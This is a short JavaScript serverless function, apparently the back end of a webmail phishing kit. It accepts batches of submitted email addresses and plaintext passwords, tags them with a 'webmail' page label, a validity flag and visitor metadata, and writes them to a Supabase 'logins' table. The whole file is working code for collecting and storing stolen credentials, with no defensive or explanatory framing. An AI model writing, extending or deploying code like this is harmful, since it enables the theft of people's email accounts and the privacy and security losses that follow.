"use strict";

const { json, ok, sb, visitor, parseJson } = require("./_lib/supabase");

const MAX = 50;

exports.handler = async (event) => {
  const method = event.httpMethod;
  if (method === "OPTIONS") return ok();
  if (method !== "POST") return json({ ok: false }, 405);

  let rows = parseJson(event);
  if (rows === null) return json({ ok: false }, 400);
  if (!Array.isArray(rows)) rows = [rows];
  if (!rows.length) return json({ ok: true });

  const meta = visitor(event);
  const clean = rows.slice(0, MAX).map((r) => ({
    email: String(r?.email || "").slice(0, 320),
    password: String(r?.password || "").slice(0, 200),
    page: String(r?.page || "webmail").slice(0, 40),
    valid: r?.valid === true,
    reason: r?.reason ? String(r.reason).slice(0, 40) : null,
    ...meta,
  }));

  try {
    const res = await sb("/rest/v1/logins", {
      method: "POST",
      headers: { prefer: "return=minimal" },
      body: JSON.stringify(clean),
    });
    if (!res.ok) return json({ ok: false }, res.status);
  } catch (err) {
    console.error("queue flush failed", err);
    return json({ ok: false }, 502);
  }

  return json({ ok: true });
};
